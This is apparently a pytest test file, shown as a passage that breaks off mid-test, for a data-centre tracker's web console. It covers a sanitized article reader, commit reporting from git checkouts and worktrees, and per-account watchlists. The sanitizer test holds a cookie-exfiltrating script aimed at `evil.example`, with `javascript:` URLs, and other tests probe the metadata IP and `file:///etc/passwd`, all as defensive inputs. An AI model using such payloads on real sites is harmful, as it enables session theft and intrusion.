# --- The article reader ------------------------------------------------------
#
# The sources modal used to frame the live page. Measured across the fifteen
# most-cited publishers, ten refuse — `X-Frame-Options` or `frame-ancestors` —
# carrying 388 of their 689 citations, `datacenterdynamics.com` (the most-cited
# publisher in the database) among them. So the modal renders a reader view of
# our own instead, and these guard the endpoint that serves it.

# Long enough that readability's scoring can tell the article from the furniture.
# On a three-sentence page it keeps everything, which says nothing about the
# algorithm — measured on a live `datacenterdynamics.com` page it drops the
# navigation and all fourteen promo images.
_FILLER = (
    "<p>Construction is expected to run through the following two years, with the "
    "first halls energised ahead of the remainder of the campus, according to "
    "filings reviewed by this publication and people familiar with the schedule.</p>"
) * 6

ARTICLE_HTML = f"""<html><head><title>Fairwater | Microsoft News</title></head><body>
<nav><a href="/x">Home</a><a href="/y">Search</a></nav>
<article>
  <h2>Ground broken at Mount Pleasant</h2>
  <p>Microsoft broke ground at Mount Pleasant this week, the company confirmed on Tuesday
     after months of speculation about the site and its eventual size.</p>
  <p>The <em>campus</em> will draw 900 MW at full build, the company said, making it one of
     the largest single sites announced in the state this year.</p>
  {_FILLER}
  <p><a href="/more">Read more</a> about the project and its grid connection timeline.</p>
  <img src="/img/site.jpg" alt="The site">
</article>
<footer>Copyright and terms of use</footer></body></html>"""

FAIRWATER = "https://news.microsoft.com/fairwater/"


@pytest.fixture
def reader_dirs(tmp_path):
    """`(article cache, reader cache)`, both empty."""
    return tmp_path / "articles", tmp_path / "reader"


def _load(db_path, url, dirs, **kw):
    from tracker.db import open_db
    from tracker.webui import article

    engine = open_db(db_path, readonly=True)
    with session_scope(engine, commit=False) as session:
        return article.load(session, url, cache_dir=dirs[0], reader_dir=dirs[1], **kw)


def _long_quote(db_path, quote):
    """Give the seeded source a sentence-length quote.

    The fixture's own is 16 characters, under the floor a mark is worth drawing
    at. A real evidence quote is a sentence.
    """
    from tracker.db import make_engine
    from tracker.models import Source

    with session_scope(make_engine(db_path)) as session:
        session.query(Source).one().quotes = json.dumps({"mw_planned": quote})


def test_the_reader_refuses_a_url_the_database_does_not_cite(seeded_db, reader_dirs):
    """The allowlist is the database itself, and that is the whole access rule.

    Without it the console is a request forwarder aimed at whatever network it
    runs on — `?url=http://169.254.169.254/...` fetched and rendered back.
    Nothing about "it only reads" limits where a reader may be pointed.
    """
    found = _load(seeded_db, "https://evil.example/internal", reader_dirs)
    assert found.body == ""
    assert "not cited" in found.error


def test_the_reader_keeps_the_article_and_drops_the_furniture(seeded_db, reader_dirs, monkeypatch):
    from tracker.webui import article

    monkeypatch.setattr(article, "_get", lambda url: (ARTICLE_HTML, ""))
    found = _load(seeded_db, FAIRWATER, reader_dirs)
    assert found.via == "reader"
    assert "Mount Pleasant" in found.body and "<h2>" in found.body
    # The navigation and the footer are not the article.
    assert "Search" not in found.body and "Copyright" not in found.body


def test_the_reader_strips_script_and_every_attribute_it_does_not_name(
    seeded_db, reader_dirs, monkeypatch
):
    """An allowlist, not a blocklist — so a construct nobody anticipated goes too.

    This is the first of three independent guards. The frame that holds the
    result is sandboxed with no `allow-` tokens, and the response carries
    `default-src 'none'`; any one of the three would do, and rendering somebody
    else's markup deserves all three.
    """
    from tracker.webui import article

    hostile = """<html><body><article>
      <p onclick="steal()" style="position:fixed" data-track="1">Mount Pleasant groundbreaking
         confirmed by the company this week, with construction already under way.</p>
      <script>fetch('//evil.example?c='+document.cookie)</script>
      <iframe src="//evil.example"></iframe>
      <form action="//evil.example"><input name="p"></form>
      <a href="javascript:alert(1)">click</a>
      <img src="javascript:alert(2)">
    </article></body></html>"""
    monkeypatch.setattr(article, "_get", lambda url: (hostile, ""))
    body = _load(seeded_db, FAIRWATER, reader_dirs).body
    for banned in ("<script", "<iframe", "<form", "<input", "onclick", "javascript:", "data-track"):
        assert banned not in body, banned
    assert "Mount Pleasant" in body


def test_a_stored_quote_is_marked_where_the_article_really_says_it(
    seeded_db, reader_dirs, monkeypatch
):
    """Marking survives an inline tag splitting the sentence.

    "The <em>campus</em> will draw 900 MW" is one sentence to a reader and three
    nodes to a parser, which is the case a naive text search silently misses.
    """
    from tracker.webui import article

    _long_quote(seeded_db, "will draw 900 MW at full build, the company said")
    monkeypatch.setattr(article, "_get", lambda url: (ARTICLE_HTML, ""))
    found = _load(seeded_db, FAIRWATER, reader_dirs)
    assert found.marks == 1
    assert 'data-field="mw_planned"' in found.body
    assert "will draw 900 MW at full build, the company said" in found.body


def test_a_quote_absent_from_the_page_is_not_marked_anyway(seeded_db, reader_dirs, monkeypatch):
    """No fuzzy fallback here, deliberately.

    The gate recovers a near-miss when it is deciding whether to *store* a value,
    because the model resolves pronouns while quoting. Drawing a highlight makes
    a different claim — "this sentence is the evidence" — so if the page has
    changed since it was cited, no mark is the honest outcome rather than a mark
    over the nearest similar sentence.
    """
    from tracker.webui import article

    _long_quote(seeded_db, "will draw 1,400 MW at full build, the company said")
    monkeypatch.setattr(article, "_get", lambda url: (ARTICLE_HTML, ""))
    found = _load(seeded_db, FAIRWATER, reader_dirs)
    assert found.marks == 0 and "<mark" not in found.body


def test_only_whitespace_and_case_are_forgiven_when_marking(seeded_db, reader_dirs, monkeypatch):
    """One rendering of a sentence differs from another by wrapping and case,
    never by words."""
    from tracker.webui import article

    _long_quote(seeded_db, "WILL   DRAW\n 900 MW at full build, the company said")
    monkeypatch.setattr(article, "_get", lambda url: (ARTICLE_HTML, ""))
    assert _load(seeded_db, FAIRWATER, reader_dirs).marks == 1


def test_the_second_open_costs_no_request(seeded_db, reader_dirs, monkeypatch):
    from tracker.webui import article

    calls = []

    def once(url):
        calls.append(url)
        return ARTICLE_HTML, ""

    monkeypatch.setattr(article, "_get", once)
    _load(seeded_db, FAIRWATER, reader_dirs)
    second = _load(seeded_db, FAIRWATER, reader_dirs)
    assert len(calls) == 1
    assert second.via == "reader-cache" and "Mount Pleasant" in second.body


def test_the_reader_falls_back_to_stored_text_rather_than_an_empty_pane(
    seeded_db, reader_dirs, monkeypatch
):
    """The library may be absent, the fetch may fail, the page may hold no
    article. The excerpt is a few hundred characters, but it is never nothing."""
    from tracker.webui import article

    monkeypatch.setattr(article, "_get", lambda url: ("", "the publisher answered 403"))
    found = _load(seeded_db, FAIRWATER, reader_dirs)
    assert found.via == "excerpt" and "900 MW" in found.body


def test_a_refused_fetch_is_not_retried_on_every_open(seeded_db, reader_dirs, monkeypatch):
    """A publisher that refuses us refuses us the next time too.

    Nothing remembered the refusal, so every open of a citation from such a site
    waited on the network again — up to the 25-second timeout — before falling
    back to the stored text it was always going to show.
    """
    from tracker.webui import article

    calls: list[str] = []

    def refused(url):
        calls.append(url)
        return "", "the publisher answered 403"

    monkeypatch.setattr(article, "_get", refused)
    first = _load(seeded_db, FAIRWATER, reader_dirs)
    second = _load(seeded_db, FAIRWATER, reader_dirs)
    assert len(calls) == 1, "the second open asked the publisher again"
    assert first.via == second.via == "excerpt"
    assert "900 MW" in second.body


def test_a_refusal_is_forgotten_after_a_while(seeded_db, reader_dirs, monkeypatch):
    """Short-lived, because a refusal can be transient and the reader view is
    worth having when the publisher relents."""
    import os
    import time as clock

    from tracker.webui import article

    monkeypatch.setattr(article, "_get", lambda url: ("", "the publisher answered 503"))
    _load(seeded_db, FAIRWATER, reader_dirs)

    remembered = reader_dirs[1] / article._digest(FAIRWATER, ".refused")
    assert remembered.is_file()
    stale = clock.time() - article.REFUSAL_TTL_S - 60
    os.utime(remembered, (stale, stale))

    monkeypatch.setattr(article, "_get", lambda url: (ARTICLE_HTML, ""))
    found = _load(seeded_db, FAIRWATER, reader_dirs)
    assert found.via == "reader", "an old refusal still stopped the fetch"
    assert not remembered.exists(), "a success clears the refusal"


def test_the_rendered_document_locks_itself_down(seeded_db, reader_dirs, monkeypatch):
    from tracker.webui import article

    monkeypatch.setattr(article, "_get", lambda url: (ARTICLE_HTML, ""))
    found = _load(seeded_db, FAIRWATER, reader_dirs)
    page = article.render(found)
    assert "default-src 'none'" in page
    assert 'name="referrer" content="no-referrer"' in page
    assert '<html lang="en" data-theme="light">' in page
    assert '<html lang="en" data-theme="dark">' in article.render(found, dark=True)


def test_the_article_route_validates_before_it_reaches_the_database(server):
    address, _ = server
    status, body = request(address, "/api/article")
    assert status == 400 and "url is required" in body["error"]
    status, body = request(address, "/api/article?url=file:///etc/passwd")
    assert status == 400 and "http or https" in body["error"]
    status, body = request(address, "/api/article?url=https%3A%2F%2Fevil.example%2Fx")
    assert status == 404 and "not cited" in body["error"]


def test_the_reader_response_replaces_the_consoles_policy_rather_than_adding_to_it(
    server, monkeypatch
):
    """Two CSP headers are intersected by the browser, not merged.

    The reader needs `img-src https:` and the console's policy says
    `img-src 'self'`; sending both would permit no images at all — a stricter
    result than either policy asks for, arrived at silently.
    """
    from tracker.webui import article

    monkeypatch.setattr(article, "_get", lambda url: (ARTICLE_HTML, ""))
    headers = headers_for(
        server[0], "/api/article?url=https%3A%2F%2Fnews.microsoft.com%2Ffairwater%2F"
    )
    policy = headers["content-security-policy"]
    assert policy.count("default-src") == 1
    assert "default-src 'none'" in policy and "img-src https: data:" in policy
    assert headers["content-type"].startswith("text/html")


def test_the_console_keeps_its_own_policy_everywhere_else(server):
    policy = headers_for(server[0], "/api/health")["content-security-policy"]
    assert "default-src 'self'" in policy and "default-src 'none'" not in policy


def test_the_reader_frame_is_sandboxed_with_no_allow_tokens():
    """It loads same-origin, so without this the document could script the
    console. `sandbox=""` gives it an opaque origin and no script at all."""
    source = (assets.STATIC_ROOT / "app.js").read_text(encoding="utf-8")
    assert 'src=${readerSrc} sandbox=""' in source


# --- Throwing away the furniture ---------------------------------------------
#
# Readability finds the article by text density and is indifferent to what shares
# a container with it. Two passes bracket it: named chrome removed before it can
# be scored, and the seams trimmed after.
#
# The kill criterion for the whole pass, fixed before it was written: **it must
# not cost a single marked quote.** Measured over fifteen publishers it cuts 101
# lines and keeps all 25.

CHROME_HTML = """<html><head><title>T</title></head>
<body class="wp-singular single single-news postid-2673 no-sidebar">
<nav class="navbar"><a href="/a">Home</a></nav>
<div class="ad-slot">Buy this thing</div>
<div class="share-bar">Share on LinkedIn</div>
<article class="post-content">
  <h2>Ground broken at Mount Pleasant</h2>
  {body}
</article>
<div class="related-posts"><h3>Related</h3><a href="/z">Another story</a></div>
<div id="disqus_thread">Comments go here</div>
<footer class="site-footer">Copyright and terms of use</footer>
</body></html>"""

PROSE = (
    "<p>Microsoft broke ground at Mount Pleasant this week, the company confirmed on "
    "Tuesday after months of speculation about the site and its eventual size.</p>"
    "<p>The <em>campus</em> will draw 900 MW at full build, the company said, making it "
    "one of the largest single sites announced in the state this year.</p>"
) + (
    "<p>Construction is expected to run through the following two years, with the first "
    "halls energised ahead of the remainder of the campus, according to filings reviewed "
    "by this publication and people familiar with the schedule.</p>"
) * 6


def _read_html(seeded_db, reader_dirs, monkeypatch, page):
    from tracker.webui import article

    monkeypatch.setattr(article, "_get", lambda url: (page, ""))
    return _load(seeded_db, FAIRWATER, reader_dirs)


def test_named_chrome_never_reaches_the_reader(seeded_db, reader_dirs, monkeypatch):
    """Ads, share rails, nav, related lists, comments and the footer, by name."""
    body = _read_html(seeded_db, reader_dirs, monkeypatch, CHROME_HTML.format(body=PROSE)).body
    for junk in (
        "Buy this thing",
        "Share on LinkedIn",
        "Another story",
        "Comments go here",
        "Copyright and terms",
        "Home",
    ):
        assert junk not in body, junk
    assert "Mount Pleasant" in body and "900 MW" in body


def test_a_class_name_on_the_body_does_not_delete_the_document(seeded_db, reader_dirs, monkeypatch):
    """`no-sidebar` in a WordPress body class matched the `sidebar` rule.

    Dropping it took the article with it, and the pass reported success —
    `stackinfra.com` came back empty. Structural elements are exempt from name
    matching, and so is anything holding most of the page's prose.
    """
    body = _read_html(seeded_db, reader_dirs, monkeypatch, CHROME_HTML.format(body=PROSE)).body
    assert "Mount Pleasant" in body


def test_a_container_too_large_to_be_chrome_is_kept_whatever_it_is_called(
    seeded_db, reader_dirs, monkeypatch
):
    """The general form of the same mistake: chrome is never most of a page."""
    page = CHROME_HTML.format(body=f'<div class="promo">{PROSE}</div>')
    assert "Mount Pleasant" in _read_html(seeded_db, reader_dirs, monkeypatch, page).body


def test_a_stop_heading_ends_the_article(seeded_db, reader_dirs, monkeypatch):
    """A Q&A or "Related stories" block that survived the class pass is cut at
    its heading, along with everything after it."""
    page = CHROME_HTML.format(
        body=PROSE + "<h3>Frequently Asked Questions</h3>"
        "<p>How big is it? Very big indeed, and here is a long answer about that.</p>"
        "<p>Who pays for the substation upgrades that the campus is going to need?</p>"
    )
    body = _read_html(seeded_db, reader_dirs, monkeypatch, page).body
    assert "Mount Pleasant" in body and "900 MW" in body
    assert "Frequently Asked" not in body and "How big is it" not in body


def test_cutting_the_tail_keeps_everything_before_it(seeded_db, reader_dirs, monkeypatch):
    """The ancestors are walked, never removed.

    A first attempt deleted the parent that still held everything kept so far, so
    three publishers came back completely empty while the pass reported success.
    """
    page = CHROME_HTML.format(
        body=f"<div><div>{PROSE}</div><div><h3>Related Articles</h3>"
        f"<p>Some other story entirely, of no relevance to this one at all.</p>"
        f"</div></div>"
    )
    body = _read_html(seeded_db, reader_dirs, monkeypatch, page).body
    assert body.count("<p>") >= 7
    assert "Related Articles" not in body and "no relevance" not in body


def test_a_signpost_goes_even_when_it_wraps_a_link(seeded_db, reader_dirs, monkeypatch):
    """ "For more information, visit <a>example.com</a>" is one sentence to a
    reader and a parent plus a child to a parser. Judging elements with children
    by their children alone let every press release keep its sign-off."""
    page = CHROME_HTML.format(
        body=PROSE + '<p>For more information, visit <a href="https://x.example">x</a></p>'
        "<p>READ MORE: Northern California Data Centers</p>"
    )
    body = _read_html(seeded_db, reader_dirs, monkeypatch, page).body
    assert "For more information" not in body and "READ MORE" not in body
    assert "Mount Pleasant" in body


def test_a_sentence_merely_mentioning_a_signpost_word_survives(seeded_db, reader_dirs, monkeypatch):
    """The junk rules are anchored. "Sources close to the project said…" is
    reporting, not a sources list."""
    keep = (
        "<p>Sources close to the project said the substation contract had not yet "
        "been awarded, and that more information was expected within weeks.</p>"
    )
    body = _read_html(
        seeded_db, reader_dirs, monkeypatch, CHROME_HTML.format(body=PROSE + keep)
    ).body
    assert "Sources close to the project" in body


def test_mojibake_the_publisher_baked_in_is_repaired(seeded_db, reader_dirs, monkeypatch):
    """`datacenterknowledge.com` serves "Cote dâ€™Ivoire" — valid UTF-8
    encoding three characters that were themselves a mis-decode upstream."""
    page = CHROME_HTML.format(
        body=PROSE + "<p>The campus in Cote dâ€™Ivoire opened, and "
        "â€œit changed everythingâ€, the operator said.</p>"
    )
    body = _read_html(seeded_db, reader_dirs, monkeypatch, page).body
    assert "Cote d’Ivoire" in body
    assert "“it changed everything”" in body


def test_real_accents_are_never_mistaken_for_mojibake():
    """The repair is kept only when the run round-trips, so text that was never
    double-encoded comes back untouched."""
    from tracker.webui import article

    for intact in (
        "Café naïve résumé Über",
        "It’s “fine” — really",
        "数据中心",
        "Nothing wrong here",
    ):
        assert article._demojibake(intact) == intact


def test_valid_utf8_beats_a_wrong_declaration():
    """Believing the page is the obvious rule and the wrong one.

    A page that declares Latin-1 and serves UTF-8 decodes *without error* as
    Latin-1 — every byte is a valid character — so a declaration-first order
    produces mojibake silently, with no exception to fall through.
    """
    from tracker.webui import article

    raw = '<meta charset="iso-8859-1"><p>Cote d’Ivoire</p>'.encode()
    assert "Cote d’Ivoire" in article._decode(raw, "text/html; charset=iso-8859-1")


def test_a_page_that_really_is_latin1_still_decodes():
    from tracker.webui import article

    raw = "<p>Café naïve</p>".encode("latin-1")
    assert "Café naïve" in article._decode(raw, "text/html; charset=iso-8859-1")


def test_health_reports_the_commit_it_is_serving(real_home, server):
    """Which version is in production is a question the deploy pipeline created.

    Code reaches the host by a poller rather than by a person, so "is my fix live
    yet?" has no answer at the keyboard, and a restart is not proof that the
    restart picked up the intended commit.
    """
    import subprocess

    from tracker.webui.server import deployed_commit

    # Cached for the process's life, and an earlier test answered it from a
    # temporary home with no checkout in it.
    deployed_commit.cache_clear()
    status, body = request(server[0], "/api/health")
    assert status == 200 and body["ok"] is True
    expected = subprocess.run(
        ["git", "rev-parse", "--short=8", "HEAD"], capture_output=True, text=True
    ).stdout.strip()
    if expected:  # a tarball install has no .git, and reports None
        assert body["commit"] == expected == deployed_commit()


# --- reading the commit out of `.git`, in all three layouts -------------------
#
# The health endpoint answers "is my fix live yet?", and it reads `.git` directly
# rather than shelling out because it answers on every health check.
#
# That read assumed `.git` is a directory. In a git worktree it is a *file* holding
# `gitdir: <path>`, so `.git/HEAD` raises `NotADirectoryError` and the commit came
# back as unknown. Harmless in production, which is an ordinary checkout — and
# corrosive everywhere else, because this project is worked on in worktrees, so the
# test above failed on every single run and the deploy runbook had to name it as an
# expected failure. A suite that is always one red is a suite nobody reads.


def _fake_checkout(root, *, head="ref: refs/heads/main", sha="abcdef1234567890"):
    """An ordinary checkout: `.git` is a directory holding HEAD and the refs."""
    git = root / ".git"
    (git / "refs" / "heads").mkdir(parents=True)
    (git / "HEAD").write_text(head + "\n", encoding="utf-8")
    (git / "refs" / "heads" / "main").write_text(sha + "\n", encoding="utf-8")
    return git


def _fake_worktree(root, common_root, *, branch="feature/x", sha="1234567890abcdef"):
    """A worktree: `.git` is a file, HEAD is private, refs are shared.

    Mirrors what git actually writes — the branch file lives under the *common*
    directory, and the worktree's gitdir only carries `HEAD` and `commondir`.
    """
    common = _fake_checkout(common_root, sha="0000000000000000")
    gitdir = common / "worktrees" / "wt"
    gitdir.mkdir(parents=True)
    (gitdir / "HEAD").write_text(f"ref: refs/heads/{branch}\n", encoding="utf-8")
    (gitdir / "commondir").write_text("../..\n", encoding="utf-8")
    ref = common / "refs" / "heads" / branch
    ref.parent.mkdir(parents=True, exist_ok=True)
    ref.write_text(sha + "\n", encoding="utf-8")
    (root / ".git").write_text(f"gitdir: {gitdir}\n", encoding="utf-8")
    return gitdir, common


@pytest.fixture
def _at(monkeypatch):
    """Point the server's idea of the install root at a directory, uncached."""

    def use(root):
        from tracker.webui import server as server_mod

        monkeypatch.setattr(server_mod, "home", lambda: root)
        server_mod.deployed_commit.cache_clear()
        return server_mod

    yield use
    from tracker.webui import server as server_mod

    server_mod.deployed_commit.cache_clear()


def test_an_ordinary_checkout_reads_its_head(tmp_path, _at):
    root = tmp_path / "repo"
    root.mkdir()
    _fake_checkout(root)
    assert _at(root).deployed_commit() == "abcdef12"


def test_a_worktree_reads_its_own_head_not_the_main_checkouts(tmp_path, _at):
    """The bug. `.git` is a file, so the old read raised and reported nothing —
    and resolving the branch against the worktree's own gitdir finds nothing
    either, because refs are shared."""
    root = tmp_path / "wt"
    root.mkdir()
    _fake_worktree(root, tmp_path / "main")
    assert _at(root).deployed_commit() == "12345678"


def test_a_worktree_whose_pointer_is_relative(tmp_path, _at):
    """Git writes this absolute in some versions and relative in others."""
    root = tmp_path / "wt"
    root.mkdir()
    gitdir, _ = _fake_worktree(root, tmp_path / "main")
    import os

    (root / ".git").write_text(
        f"gitdir: {os.path.relpath(gitdir, root)}\n".replace("\\", "/"), encoding="utf-8"
    )
    assert _at(root).deployed_commit() == "12345678"


def test_a_packed_ref_is_found_in_the_shared_directory(tmp_path, _at):
    """`git gc` removes the loose file. In a worktree `packed-refs` is the main
    checkout's, so looking for it beside HEAD finds nothing."""
    root = tmp_path / "wt"
    root.mkdir()
    _, common = _fake_worktree(root, tmp_path / "main")
    (common / "refs" / "heads" / "feature" / "x").unlink()
    (common / "packed-refs").write_text(
        "# pack-refs with: peeled fully-peeled sorted\n"
        "1234567890abcdef1234567890abcdef12345678 refs/heads/feature/x\n",
        encoding="utf-8",
    )
    assert _at(root).deployed_commit() == "12345678"


def test_a_detached_head_reports_the_sha_it_is_on(tmp_path, _at):
    root = tmp_path / "repo"
    root.mkdir()
    _fake_checkout(root, head="deadbeefcafebabe")
    assert _at(root).deployed_commit() == "deadbeef"


def test_no_checkout_at_all_reports_nothing(tmp_path, _at):
    """A tarball install has no `.git`, and the endpoint says so rather than
    raising on a health check."""
    root = tmp_path / "tarball"
    root.mkdir()
    assert _at(root).deployed_commit() is None


def test_a_git_file_pointing_nowhere_reports_nothing(tmp_path, _at):
    """Whatever is wrong with the checkout, the health endpoint must answer."""
    root = tmp_path / "broken"
    root.mkdir()
    (root / ".git").write_text("gitdir: /nowhere/at/all\n", encoding="utf-8")
    assert _at(root).deployed_commit() is None


def test_an_unreadable_git_file_reports_nothing(tmp_path, _at):
    root = tmp_path / "odd"
    root.mkdir()
    (root / ".git").write_text("this is not a gitdir pointer\n", encoding="utf-8")
    assert _at(root).deployed_commit() is None


# --- the watchlist, the one write on the reading console --------------------
#
# **Every test here needs somebody signed in**, which is the change: a watchlist
# belongs to an account, so there is no such thing as "the" list any more. The
# `reader` fixture is a console with one account on it and a cookie for that
# account; `as_reader` is `request` with the cookie attached.


@pytest.fixture
def reader(seeded_db):
    """A console with one account, and a session cookie for it."""
    from http.server import ThreadingHTTPServer

    account_id = _account(seeded_db)
    console = Console(seeded_db)
    handler = type("Bound", (Handler,), {"console": console})
    httpd = ThreadingHTTPServer(("127.0.0.1", 0), handler)
    httpd.daemon_threads = True
    threading.Thread(target=httpd.serve_forever, kwargs=FAST_POLL, daemon=True).start()
    try:
        address = httpd.server_address
        status, cookie = sign_in(address)
        assert status == 200, "the fixture could not sign in"
        yield address, console, cookie, account_id
    finally:
        httpd.shutdown()
        httpd.server_close()
        console.close()


def as_reader(address, cookie, path, method="GET", body=None):
    """`request`, with a session on it."""
    status, _headers, payload = raw(address, path, method, body, cookie=cookie)
    try:
        return status, json.loads(payload)
    except ValueError:
        return status, payload


def test_a_watchlist_needs_an_account_not_merely_a_session(server):
    """On a console with nobody signed in there is no list to edit.

    An unowned watch is the shared list that accounts exist to replace, so the
    refusal says that rather than inventing an owner — and `/api/updates` still
    answers, with the whole database, which is what an anonymous reader wants.
    """
    address, _ = server
    status, body = request(
        address, "/api/watch", method="POST", body={"action": "add", "entry": "xAI"}
    )
    assert status == 403
    assert "belongs to an account" in body["error"]

    _status, updates = request(address, "/api/updates")
    assert updates["watching_everything"] is True
    assert updates["allow_watch"] is False, "so the page draws no editor"


def test_two_readers_do_not_see_each_other_s_list(seeded_db):
    """The property the whole change is for."""
    from http.server import ThreadingHTTPServer

    _account(seeded_db, "alice@example.com")
    _account(seeded_db, "bob@example.com")
    console = Console(seeded_db)
    handler = type("Bound", (Handler,), {"console": console})
    httpd = ThreadingHTTPServer(("127.0.0.1", 0), handler)
    httpd.daemon_threads = True
    threading.Thread(target=httpd.serve_forever, kwargs=FAST_POLL, daemon=True).start()
    try:
        address = httpd.server_address
        _, alice = sign_in(address, email="alice@example.com")
        _, bob = sign_in(address, email="bob@example.com")

        as_reader(address, alice, "/api/watch", "POST", {"action": "add", "entry": "Microsoft"})
        _status, hers = as_reader(
            address, bob, "/api/watch", "POST", {"action": "add", "entry": "xAI"}
        )
        assert [w["entry"] for w in hers["watchlist"]] == ["xAI"], "bob sees only his"

        _status, mine = as_reader(address, alice, "/api/updates?days=36500")
        assert [w["entry"] for w in mine["watchlist"]] == ["Microsoft"]

        # And one cannot drop the other's entry.
        _status, dropped = as_reader(
            address, bob, "/api/watch", "POST", {"action": "remove", "entry": "Microsoft"}
        )
        assert dropped["removed"] is False
        _status, still = as_reader(address, alice, "/api/updates?days=36500")
        assert [w["entry"] for w in still["watchlist"]] == ["Microsoft"]

        # Nor does the payload carry whose it is.
        assert "owner" not in still["watchlist"][0]
    finally:
        httpd.shutdown()
        httpd.server_close()


def test_the_watchlist_write_lands_in_the_database(reader, seeded_db):
    """The page and `tracker watch` are one list, so this checks the row itself."""
    from sqlalchemy import select

    from tracker.db import open_db, session_scope
    from tracker.models import Watch

    address, _console, cookie, account_id = reader
    status, body = as_reader(
        address, cookie, "/api/watch", "POST", {"action": "add", "entry": "Microsoft"}
    )
    assert status == 200
    assert body["created"] is True
    assert [w["entry"] for w in body["watchlist"]] == ["Microsoft"]

    with session_scope(open_db(seeded_db), commit=False) as session:
        rows = session.scalars(select(Watch)).all()
        assert [(r.entry, r.company_key, r.account_id) for r in rows] == [
            ("Microsoft", "microsoft", account_id)
        ], "the row is filed under whoever wrote it"

    # And the digest narrows to it, which is the whole point of writing it.
    _status, updates = as_reader(address, cookie, "/api/updates?days=36500")
    assert updates["watching_everything"] is False
    assert [e["entry"] for e in updates["entities"]] == ["Microsoft"]


def test_the_updates_page_resolves_the_watchlist_once(reader, monkeypatch):
    """Resolving a watchlist walks every project's company keys — 35-85 ms on a copy
    of production — and the route did it twice: once inside `feed.digest`, once
    more to draw the list beside the digest, from the same session."""
    from tracker import watchlist

    address, _console, cookie, _id = reader
    as_reader(address, cookie, "/api/watch", "POST", {"action": "add", "entry": "Microsoft"})

    calls: list[int] = []
    real = watchlist.watched
    monkeypatch.setattr(
        watchlist, "watched", lambda *args, **kw: (calls.append(1), real(*args, **kw))[1]
    )
    status, body = as_reader(address, cookie, "/api/updates?days=36500")
    assert status == 200
    assert [w["entry"] for w in body["watchlist"]] == ["Microsoft"]
    assert [e["entry"] for e in body["entities"]] == ["Microsoft"]
    assert len(calls) == 1


def test_the_watchlist_write_answers_rather_than_hanging(reader):
    """It shipped reading the request body twice, which blocks on `rfile` forever.

    `do_POST` reads the body once, up front, and every route below takes that
    value — there is a comment there saying so, and this route was written against
    it. A 30-second client timeout in `request` is what makes this a failure rather
    than a hung suite.
    """
    address, _console, cookie, _id = reader
    status, _body = as_reader(
        address, cookie, "/api/watch", "POST", {"action": "add", "entry": "Google"}
    )
    assert status == 200


def test_removing_a_watch(reader):
    address, _console, cookie, _id = reader
    as_reader(address, cookie, "/api/watch", "POST", {"action": "add", "entry": "Meta"})
    status, body = as_reader(
        address, cookie, "/api/watch", "POST", {"action": "remove", "entry": "meta"}
    )
    assert status == 200 and body["removed"] is True and body["watchlist"] == []


def test_the_watchlist_write_refuses_what_it_cannot_store(reader):
    """A 400 with a reason, not a 500 and not a silent no-op."""
    address, _console, cookie, _id = reader
    for body in (
        {"action": "sudo", "entry": "xAI"},
        {"action": "add", "entry": ""},
        {"action": "add"},
        {"action": "add", "entry": " | Colossus"},
        {"action": "add", "entry": "xAI", "note": {"not": "a string"}},
    ):
        status, _ = as_reader(address, cookie, "/api/watch", "POST", body)
        assert status == 400, body


def test_the_watchlist_write_can_be_switched_off(seeded_db):
    """`--no-watch-edits` for a deployment that wants the page strictly read-only.

    It wins over having an account, which is the ordering that matters: the flag
    is the operator's decision about the deployment and a session is not.
    """
    from http.server import ThreadingHTTPServer

    _account(seeded_db)
    console = Console(seeded_db, allow_watch=False)
    handler = type("Bound", (Handler,), {"console": console})
    httpd = ThreadingHTTPServer(("127.0.0.1", 0), handler)
    httpd.daemon_threads = True
    thread = threading.Thread(target=httpd.serve_forever, kwargs=FAST_POLL, daemon=True)
    thread.start()
    try:
        address = httpd.server_address
        _, cookie = sign_in(address)
        status, _ = as_reader(
            address, cookie, "/api/watch", "POST", {"action": "add", "entry": "xAI"}
        )
        assert status == 403
        # The page is told, so it does not render an editor that cannot work.
        _status, updates = as_reader(address, cookie, "/api/updates")
        assert updates["allow_watch"] is False
    finally:
        httpd.shutdown()
        httpd.server_close()


def test_the_one_write_is_still_a_write(seeded_db):
    """The console reads, with exactly one exception, and this is it.

    A watch cannot touch a project, a citation or a figure, cannot start a run —
    there is nothing left to start — and cannot spend a token. That narrowness is
    the whole argument for allowing it at all on a published page.
    """
    from http.server import ThreadingHTTPServer

    _account(seeded_db)
    console = Console(seeded_db)
    handler = type("Bound", (Handler,), {"console": console})
    httpd = ThreadingHTTPServer(("127.0.0.1", 0), handler)
    httpd.daemon_threads = True
    thread = threading.Thread(target=httpd.serve_forever, kwargs=FAST_POLL, daemon=True)
    thread.start()
    try:
        address = httpd.server_address
        assert console.allow_watch is True
        _, cookie = sign_in(address)
        status, _ = as_reader(
            address, cookie, "/api/watch", "POST", {"action": "add", "entry": "xAI"}
        )
        assert status == 200
        # ... and there is no run route to reach at all.
        status, _ = as_reader(address, cookie, "/api/run", "POST", {"cmd": "stats", "flags": {}})
        assert status == 404
    finally:
        httpd.shutdown()
        httpd.server_close()


def test_watch_all_is_off_by_default_and_toggles_per_account(seeded_db):
    """The button behind "watch everything", and the default 0022 inverted.

    An empty watchlist used to mean the whole database, so two accounts that had
    asked for nothing saw identical full pages — indistinguishable from a list
    that had leaked between them. Now it means nothing, and wanting all of it is a
    thing one person turns on without touching anybody else's page.
    """
    import threading
    from http.server import ThreadingHTTPServer

    _account(seeded_db, "alice@example.com")
    _account(seeded_db, "bob@example.com")
    console = Console(seeded_db)
    handler = type("Bound", (Handler,), {"console": console})
    httpd = ThreadingHTTPServer(("127.0.0.1", 0), handler)
    httpd.daemon_threads = True
    threading.Thread(target=httpd.serve_forever, kwargs=FAST_POLL, daemon=True).start()
    try:
        address = httpd.server_address
        _, alice = sign_in(address, email="alice@example.com")
        _, bob = sign_in(address, email="bob@example.com")

        _status, before = as_reader(address, alice, "/api/updates?days=36500")
        assert before["watch_all"] is False, "off by default"
        assert before["watching_everything"] is False, "an empty list watches nothing"
        assert before["projects_watched"] == 0

        _status, on = as_reader(
            address, alice, "/api/watch", "POST", {"action": "watch_all", "value": True}
        )
        assert on["watch_all"] is True

        _status, hers = as_reader(address, alice, "/api/updates?days=36500")
        assert hers["watching_everything"] is True
        assert hers["projects_watched"] > 0, "she asked for all of them"

        # Bob's page is untouched — the whole point of storing it per account.
        _status, his = as_reader(address, bob, "/api/updates?days=36500")
        assert his["watch_all"] is False
        assert his["projects_watched"] == 0

        _status, off = as_reader(
            address, alice, "/api/watch", "POST", {"action": "watch_all", "value": False}
        )
        assert off["watch_all"] is False
        _status, after = as_reader(address, alice, "/api/updates?days=36500")
